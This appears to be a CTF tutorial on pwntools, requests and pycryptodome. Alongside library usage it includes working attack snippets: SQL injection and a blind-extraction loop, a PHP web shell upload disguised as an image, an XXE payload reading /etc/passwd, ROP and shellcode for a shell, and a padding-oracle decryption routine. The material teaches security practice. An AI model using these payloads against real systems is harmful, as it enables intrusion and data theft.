## Python for CTF: Essential Libraries

### Why Python Is the CTF Scripting Language

Python occupies a unique position in CTF tooling: it is simultaneously the fastest language to write exploit code in, has the broadest library ecosystem for security tasks, and interfaces cleanly with binary data, network sockets, and cryptographic primitives. The three libraries covered here — `pwntools`, `requests`, and `pycryptodome` — collectively cover binary exploitation, web interaction, and cryptography, which together account for the majority of CTF categories.

This document covers each library at the level needed to build working CTF solvers, not general-purpose applications.

---

### Binary Data Fundamentals First

Before the libraries, internalize how Python 3 handles raw bytes — this underlies everything.

```python
# bytes literals
b"\x41\x42\x43"          # b'ABC' — hex escape to bytes
b"ABC"                    # same thing

# conversions
int.to_bytes(0x414243, 3, 'big')    # b'ABC' — int → bytes, big-endian
int.from_bytes(b'ABC', 'big')       # 4276803 — bytes → int

# bytearray is mutable bytes
buf = bytearray(b"\x00" * 16)
buf[0] = 0x41              # mutate in place

# hex string ↔ bytes
bytes.fromhex("414243")    # b'ABC'
b"ABC".hex()               # '414243'

# struct: pack/unpack C-style binary structures
import struct
struct.pack("<I", 0xdeadbeef)     # b'\xef\xbe\xad\xde' — little-endian uint32
struct.unpack("<IH", data)        # unpack uint32 + uint16 from bytes
# format chars: I=uint32, H=uint16, B=uint8, Q=uint64, i=int32
# < = little-endian, > = big-endian, = = native
```

**Key Point:** `struct.pack` and `struct.unpack` are what you use when pwntools is unavailable or when parsing binary protocol headers in forensics/traffic analysis challenges.

---

### pwntools

#### What It Is

pwntools is a CTF framework and exploit development library. Its two core capabilities are:

1. **Process/socket interaction** — send and receive bytes from local processes, remote TCP sockets, or serial connections through a unified interface
2. **Binary construction utilities** — packing integers into bytes, building ROP chains, working with ELF files, encoding shellcode

It is the standard library for binary exploitation and is also useful in any challenge requiring programmatic interaction with a service.

#### Connecting to a Target

```python
from pwn import *

# Local process (binary exploitation, reversing with interaction)
p = process("./challenge")

# Remote TCP connection (most CTF challenges)
p = remote("ctf.example.com", 1337)

# With explicit timeout (prevents hanging on misbehaving services)
p = remote("ctf.example.com", 1337, timeout=10)

# SSH tunnel (machine exploitation / post-exploitation)
s = ssh(host="ctf.example.com", user="ctf", password="ctf")
p = s.process("/challenge/binary")
```

**Key Point:** `process` and `remote` share an identical send/receive API. Write your exploit against `process` for local testing, then swap to `remote` for the actual challenge with one line change. [Inference] Behavior may differ if the remote binary has different ASLR, stack canary state, or libc version — local testing validates logic, not necessarily offsets.

#### Sending and Receiving

```python
# Sending
p.send(b"data")              # send raw bytes, no newline
p.sendline(b"data")          # send bytes + b"\n"
p.sendafter(b"prompt:", b"data")   # wait for prompt, then send
p.sendlineafter(b"prompt:", b"data")  # wait for prompt, then send + newline

# Receiving
p.recv(n)                    # receive exactly n bytes (blocks until available)
p.recvn(n)                   # alias for recv(n)
p.recvline()                 # receive until \n (inclusive)
p.recvuntil(b"marker")       # receive until marker string appears (inclusive)
p.recvall()                  # receive until EOF
p.clean()                    # receive all buffered data with short timeout

# Interactive mode — hands control back to your terminal
p.interactive()
# Use after getting a shell: p.sendline(b"cat flag.txt") then p.interactive()
```

**Key Point:** `recvuntil` is the most commonly used receive call in CTF exploits. It blocks until the server sends the delimiter, then returns everything up to and including it. If the delimiter never arrives, it hangs — use `timeout` parameter: `p.recvuntil(b"$ ", timeout=5)`.

#### Packing and Unpacking Integers

```python
from pwn import *

# Pack integer to bytes (respects context.arch and context.endian)
context.arch = 'amd64'        # sets default word size to 64-bit
p64(0xdeadbeef)               # → b'\xef\xbe\xad\xde\x00\x00\x00\x00' (8 bytes, LE)
p32(0xdeadbeef)               # → b'\xef\xbe\xad\xde' (4 bytes, LE)
p16(0x4141)                   # → b'AA' (2 bytes, LE)
p8(0x41)                      # → b'A' (1 byte)

# Unpack bytes to integer
u64(b'\xef\xbe\xad\xde\x00\x00\x00\x00')   # → 0xdeadbeef
u32(b'\xef\xbe\xad\xde')                    # → 0xdeadbeef

# Unpacking partial reads (leak parsing in heap/stack exploits)
u64(p.recvline().strip().ljust(8, b"\x00"))
# ljust pads to 8 bytes if the leaked address has leading null truncation
```

**Key Point:** `p64`/`u64` default to little-endian. Pass `endian='big'` for network byte order. The context object sets global defaults so you do not repeat yourself across a long exploit script.

#### context Object

```python
context.arch    = 'amd64'      # 'i386', 'arm', 'aarch64', 'mips'
context.os      = 'linux'
context.endian  = 'little'     # 'big'
context.log_level = 'debug'    # shows all send/recv traffic — essential for debugging
                               # other levels: 'info', 'warning', 'error'
```

Setting `context.log_level = 'debug'` makes pwntools print every byte sent and received in hex + ASCII. Use this when your exploit is not working and you cannot tell what the server is actually sending back.

#### ELF — Working with Binary Files

```python
from pwn import *

elf = ELF("./challenge")

# Addresses
elf.address                    # base load address (0 if not PIE, 0 for PIE before rebasing)
elf.symbols['main']            # address of symbol 'main'
elf.got['printf']              # GOT entry address for printf
elf.plt['printf']              # PLT stub address for printf
elf.functions['vuln'].address  # address of function 'vuln'

# Searching
elf.search(b"/bin/sh")         # generator of addresses containing the string
next(elf.search(b"/bin/sh\x00"))  # first occurrence

# Sections
elf.bss()                      # address of .bss section (writeable, zeroed)
elf.section(".data")           # raw bytes of .data section

# Rebase for PIE binaries (after leaking base address)
elf.address = leaked_base
# Now all elf.symbols, elf.got, elf.plt are offset-corrected
```

**Key Point:** `elf.got['func']` gives you the address of the GOT entry — the memory location that holds the resolved address of `func`. `elf.plt['func']` gives you the PLT stub — the code that reads from the GOT. For GOT overwrite exploits, you write to `elf.got['func']`. For ROP, you call `elf.plt['func']`.

#### ROP Chain Construction

```python
from pwn import *

elf = ELF("./challenge")
rop = ROP(elf)

# Find gadgets
rop.find_gadget(['pop rdi', 'ret'])    # returns Gadget object with .address
rop.find_gadget(['ret'])               # bare ret — for stack alignment (required before MOVAPS in glibc)

# Build chain
rop.raw(rop.find_gadget(['pop rdi', 'ret']).address)
rop.raw(next(elf.search(b"/bin/sh\x00")))
rop.raw(elf.plt['system'])

# Or using pwntools' higher-level ROP API
rop.system(next(elf.search(b"/bin/sh\x00")))

# Get chain bytes
chain = rop.chain()
```

#### Shellcode

```python
from pwn import *

context.arch = 'amd64'
context.os   = 'linux'

# Generate shellcode
sc = shellcraft.sh()           # /bin/sh shellcode (text form, assembly)
sc_bytes = asm(shellcraft.sh()) # assemble to bytes

# Assemble arbitrary instructions
nop_sled = asm("nop") * 16
syscall  = asm("syscall")

# Disassemble bytes
print(disasm(b"\x48\x31\xff\x48\x31\xf6"))
# → xor rdi, rdi
#   xor rsi, rsi
```

#### Logging and Debugging

```python
log.info("Leaked address: %#x", leaked)       # [*] Leaked address: 0x7f...
log.success("Got shell!")                      # [+] Got shell!
log.warning("Offset may be wrong")            # [!] Offset may be wrong
log.debug("Raw recv: %s", data.hex())         # [DEBUG] only if log_level='debug'

# Attach GDB to local process mid-exploit
gdb.attach(p, gdbscript="""
break *vuln+42
continue
""")
# Opens a new terminal with GDB attached at the specified breakpoint
```

---

### requests

#### What It Is

`requests` is the standard Python HTTP client library. In CTF web exploitation challenges, you use it to:
- Automate multi-step authentication flows
- Send crafted payloads (SQLi, SSTI, command injection) programmatically
- Handle cookies and sessions across multiple requests
- Exfiltrate data from blind injection endpoints
- Fuzz parameters faster than a browser can

#### Basic Usage

```python
import requests

# GET request
r = requests.get("https://ctf.example.com/page")
r.status_code     # 200, 302, 403, 500 ...
r.text            # response body as string
r.content         # response body as bytes
r.headers         # response headers as dict-like object
r.cookies         # response cookies as RequestsCookieJar

# POST request with form data
r = requests.post("https://ctf.example.com/login", data={
    "username": "admin",
    "password": "password"
})

# POST request with JSON body
r = requests.post("https://ctf.example.com/api", json={
    "query": "{ flag }"
})

# Custom headers
r = requests.get("https://ctf.example.com/", headers={
    "X-Forwarded-For": "127.0.0.1",
    "User-Agent": "Mozilla/5.0"
})
```

#### Sessions — Maintaining State

Most web CTF challenges require authentication. Use `requests.Session` to persist cookies and headers across requests automatically.

```python
import requests

s = requests.Session()

# Login — session stores the returned cookie
s.post("https://ctf.example.com/login", data={
    "username": "admin' OR '1'='1",
    "password": "irrelevant"
})

# Subsequent requests carry the session cookie automatically
r = s.get("https://ctf.example.com/flag")
print(r.text)

# Inspect or modify cookies directly
s.cookies.set("admin", "1")
s.cookies.set("role", "superuser")

# Set a header that persists for all session requests
s.headers.update({"Authorization": "Bearer stolen_token"})
```

**Key Point:** Without `Session`, you manage cookies manually, which is error-prone. Always use `Session` for multi-step web challenges.

#### Handling Redirects

```python
# By default, requests follows redirects
r = requests.get("https://ctf.example.com/admin")

# Disable redirect following — examine the 302 response directly
r = requests.get("https://ctf.example.com/admin", allow_redirects=False)
r.headers['Location']   # where the redirect points

# In session context
s.get(url, allow_redirects=False)
```

**Why this matters:** Some challenges redirect you away from a flag-containing response if you follow the redirect. The flag is in the body of the 302 response, not the destination.

#### Sending Arbitrary Payloads

```python
import requests

# SQL injection in parameter
payload = "' UNION SELECT flag FROM flags-- -"
r = requests.get("https://ctf.example.com/item", params={"id": payload})
# params= encodes as query string: ?id=...
# requests handles URL encoding automatically

# To send raw unencoded query string (bypass WAF that decodes first):
r = requests.get("https://ctf.example.com/item?id=" + payload)

# File upload
files = {"upload": ("shell.php", b"<?php system($_GET['cmd']); ?>", "image/jpeg")}
r = requests.post("https://ctf.example.com/upload", files=files)
# files= sends as multipart/form-data
# The tuple is (filename, content, content-type) — fake content-type to bypass filters

# Raw body (SSRF, XXE, deserialization)
xml_payload = b"""<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>"""
r = requests.post("https://ctf.example.com/parse", data=xml_payload,
                  headers={"Content-Type": "application/xml"})
```

#### Proxying Through Burp

```python
proxies = {
    "http":  "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080"
}
r = requests.get("https://ctf.example.com/", proxies=proxies, verify=False)
# verify=False disables SSL certificate validation — needed when proxying through Burp
# suppress the InsecureRequestWarning:
import urllib3; urllib3.disable_warnings()
```

**Key Point:** Routing through Burp lets you inspect and replay requests from both the browser and your script simultaneously. Indispensable for understanding multi-step flows before scripting them.

#### Blind Injection Automation

```python
import requests
import string

s = requests.Session()
s.post("https://ctf.example.com/login", data={"user": "admin", "pass": "admin"})

flag = ""
for i in range(1, 50):
    for c in string.printable:
        payload = f"' AND SUBSTRING(flag,{i},1)='{c}'-- -"
        r = s.get("https://ctf.example.com/search", params={"q": payload})
        if "Welcome" in r.text:   # true-condition indicator
            flag += c
            print(f"Flag so far: {flag}")
            break
    else:
        break   # no character matched — end of flag

print("Flag:", flag)
```

**Key Points:**
- `string.printable` is 100 characters — narrow it to `string.ascii_letters + string.digits + "{}_"` for speed
- The true-condition indicator (`"Welcome"` in the example) must be identified by manually testing the injection first
- [Inference] This approach makes O(n × charset) requests. For long flags, add `threading` or `concurrent.futures` to parallelize

---

### pycryptodome

#### What It Is

`pycryptodome` is a self-contained Python cryptographic library providing implementations of ciphers, hash functions, public-key algorithms, and utilities. It is the standard library for cryptography CTF challenges because it exposes low-level primitives — you can manipulate IVs, keys, nonces, and ciphertext bytes directly.

Install check: `from Crypto.Cipher import AES` — if this works, pycryptodome is installed.

#### Symmetric Ciphers: AES

AES is the most common symmetric cipher in CTF crypto challenges.

```python
from Crypto.Cipher import AES

key = b"0123456789abcdef"    # 16 bytes = AES-128; 24 = AES-192; 32 = AES-256

# ECB mode — no IV, each block encrypted independently
cipher = AES.new(key, AES.MODE_ECB)
ct = cipher.encrypt(b"YELLOW SUBMARINE")   # plaintext must be multiple of 16 bytes
pt = AES.new(key, AES.MODE_ECB).decrypt(ct)

# CBC mode — requires IV, each block XOR'd with previous ciphertext block
iv = b"\x00" * 16
cipher = AES.new(key, AES.MODE_CBC, iv=iv)
ct = cipher.encrypt(b"A" * 32)
pt = AES.new(key, AES.MODE_CBC, iv=iv).decrypt(ct)

# CTR mode — turns AES into a stream cipher, no padding needed
from Crypto.Util import Counter
ctr = Counter.new(128)
cipher = AES.new(key, AES.MODE_CTR, counter=ctr)
ct = cipher.encrypt(b"any length plaintext")
# CTR decryption is identical to encryption (XOR stream)
pt = AES.new(key, AES.MODE_CTR, counter=Counter.new(128)).encrypt(ct)

# GCM mode — authenticated encryption
cipher = AES.new(key, AES.MODE_GCM, nonce=b"\x00"*12)
ct, tag = cipher.encrypt_and_digest(b"plaintext")
# Decryption + authentication
cipher = AES.new(key, AES.MODE_GCM, nonce=b"\x00"*12)
pt = cipher.decrypt_and_verify(ct, tag)   # raises ValueError if tag invalid
```

**Key Point:** A `cipher` object in pycryptodome is **stateful** and **single-use**. After calling `encrypt` once, calling it again continues from where the state left off (for stream modes) or raises an error (for block modes). Always create a new `AES.new(...)` for each operation.

#### Padding

Block ciphers require plaintext to be a multiple of the block size. PKCS#7 is the standard padding scheme.

```python
from Crypto.Util.Padding import pad, unpad

plaintext = b"Hello"
padded = pad(plaintext, 16)     # → b'Hello\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b'
# PKCS#7: pad byte value = number of bytes added
# 16 - 5 = 11 bytes of padding, each with value \x0b (11 decimal)

recovered = unpad(padded, 16)   # → b'Hello'
# unpad validates that padding is correct — raises ValueError on invalid padding
# This is what causes padding oracle vulnerability: error vs no-error is an oracle
```

**Key Point:** The padding oracle attack exploits the fact that `unpad` raises an error on invalid padding. If an AES-CBC decryption service tells you (in any way — error message, timing, different HTTP response) whether the padding is valid, you can decrypt arbitrary ciphertext one byte at a time without the key.

#### Hashing

```python
from Crypto.Hash import SHA256, SHA1, MD5, HMAC, SHA3_256

# Basic hash
h = SHA256.new()
h.update(b"data")
digest = h.hexdigest()      # hex string
digest = h.digest()         # raw bytes

# One-liner
SHA256.new(b"data").hexdigest()

# HMAC
h = HMAC.new(key, b"message", digestmod=SHA256)
mac = h.hexdigest()

# Hash length extension attack target: SHA256 / SHA1 / MD5 with Merkle-Damgård construction
# pycryptodome does not implement length extension directly — use hashpumpy:
# import hashpumpy; hashpumpy.hashpump(old_mac, old_data, append_data, key_length)
```

#### RSA

```python
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP
from Crypto.Util.number import getPrime, inverse, long_to_bytes, bytes_to_long

# Generate key pair
key = RSA.generate(2048)
pub = key.publickey()

# Export / import
pem = key.export_key()          # PEM bytes
key = RSA.import_key(pem)       # load from PEM

# Access raw parameters
key.n   # modulus
key.e   # public exponent
key.d   # private exponent
key.p   # prime p
key.q   # prime q

# Raw RSA (textbook RSA — no padding, what CTF challenges use)
m = bytes_to_long(b"secret")
c = pow(m, key.e, key.n)           # encrypt: c = m^e mod n
m = pow(c, key.d, key.n)           # decrypt: m = c^d mod n
plaintext = long_to_bytes(m)

# Reconstruct private key from known p, q, e
from Crypto.PublicKey import RSA
p, q, e = ..., ..., ...
n = p * q
phi = (p - 1) * (q - 1)
d = inverse(e, phi)        # modular inverse: e*d ≡ 1 (mod phi)
key = RSA.construct((n, e, d, p, q))
```

**Key Point:** `Crypto.Util.number.inverse(a, m)` computes the modular inverse of `a` mod `m` using the extended Euclidean algorithm. This is what you use to compute `d` from `e` and `φ(n)` when you have factored `n`. `pow(base, exp, mod)` in Python is built-in and uses fast modular exponentiation — use it directly, do not import anything for this.

#### Number Theory Utilities

```python
from Crypto.Util.number import (
    getPrime,          # generate a random prime of given bit length
    isPrime,           # primality test
    inverse,           # modular inverse
    long_to_bytes,     # integer → bytes (big-endian)
    bytes_to_long,     # bytes → integer (big-endian)
    GCD,               # greatest common divisor
    size,              # bit length of integer
)

getPrime(512)                     # random 512-bit prime
isPrime(65537)                    # True
inverse(3, 26)                    # 9 — because 3*9 = 27 ≡ 1 (mod 26)
long_to_bytes(0x48656c6c6f)       # b'Hello'
bytes_to_long(b'Hello')           # 0x48656c6c6f = 448378203247
GCD(12, 8)                        # 4
```

#### XOR Utilities

```python
from pwn import xor     # pwntools xor is more convenient for CTF use

# XOR two byte strings (cycling the shorter one)
xor(b"AAAA", b"\x01")          # b'@@@@ ' — repeating key XOR
xor(b"ciphertext", b"key")     # key cycles to match ciphertext length

# pycryptodome equivalent (manual)
from itertools import cycle
ct = b"ciphertext"
key = b"key"
pt = bytes(a ^ b for a, b in zip(ct, cycle(key)))
```

---

### Combining the Libraries: Worked Exploit Pattern

**Challenge:** A service encrypts the flag under AES-CBC and gives you a padding oracle. You intercept the ciphertext.

```python
from pwn import remote
from Crypto.Util.Padding import unpad

HOST, PORT = "ctf.example.com", 1337
BLOCK = 16

def oracle(ct: bytes) -> bool:
    """Returns True if padding is valid."""
    p = remote(HOST, PORT, level='error')   # level='error' suppresses pwntools output
    p.recvuntil(b"Enter ciphertext: ")
    p.sendline(ct.hex().encode())
    result = p.recvline()
    p.close()
    return b"Valid" in result    # challenge-specific

def decrypt_block(ct_block: bytes, prev_block: bytes) -> bytes:
    """Decrypt one AES-CBC block using padding oracle."""
    intermediate = bytearray(16)
    for i in range(15, -1, -1):
        pad_byte = 16 - i
        crafted_prev = bytearray(16)
        # Set already-found bytes to produce correct padding
        for j in range(i + 1, 16):
            crafted_prev[j] = intermediate[j] ^ pad_byte
        # Brute-force current byte
        for guess in range(256):
            crafted_prev[i] = guess
            if oracle(bytes(crafted_prev) + ct_block):
                intermediate[i] = guess ^ pad_byte
                break
    # XOR intermediate with actual previous block to get plaintext
    return bytes(x ^ y for x, y in zip(intermediate, prev_block))

# Use: split ciphertext into blocks, decrypt each with preceding block as IV
```

**Key Points:**
- The oracle function abstracts the network interaction — changing from `remote` to a local function requires changing only this function
- The intermediate state is the AES block cipher output before XOR — the oracle reveals it one byte at a time
- [Inference] This implementation makes up to 256 × 16 = 4096 oracle calls per block. Real challenges may rate-limit or timeout — add delays or parallelize with care

---

### Quick Reference: Library Import Map

| Task | Library | Import |
|---|---|---|
| Connect to remote | pwntools | `from pwn import remote` |
| Pack integer to bytes | pwntools | `from pwn import p64, p32` |
| Parse ELF | pwntools | `from pwn import ELF` |
| Build ROP chain | pwntools | `from pwn import ROP` |
| HTTP requests | requests | `import requests` |
| Persistent HTTP session | requests | `requests.Session()` |
| AES encrypt/decrypt | pycryptodome | `from Crypto.Cipher import AES` |
| RSA operations | pycryptodome | `from Crypto.PublicKey import RSA` |
| Modular inverse | pycryptodome | `from Crypto.Util.number import inverse` |
| Bytes ↔ int | pycryptodome | `from Crypto.Util.number import long_to_bytes, bytes_to_long` |
| PKCS7 padding | pycryptodome | `from Crypto.Util.Padding import pad, unpad` |
| Hashing | pycryptodome | `from Crypto.Hash import SHA256` |
| XOR bytes | pwntools | `from pwn import xor` |

---

**Related Topics:**
- Padding oracle attack implementation and automation
- RSA attack patterns: small e, common modulus, Wiener's attack, Coppersmith
- Python `struct` module for binary protocol parsing
- `z3` solver library for constraint-solving CTF challenges
- `angr` for symbolic execution and binary analysis
- `requests` with `threading` or `asyncio` for parallel brute-forcing
- Hash length extension attacks with `hashpumpy`
- AES-CTR nonce reuse attack implementation
- Socket programming with `socket` module as pwntools alternative
- Scripting format string exploits with pwntools `fmtstr_payload`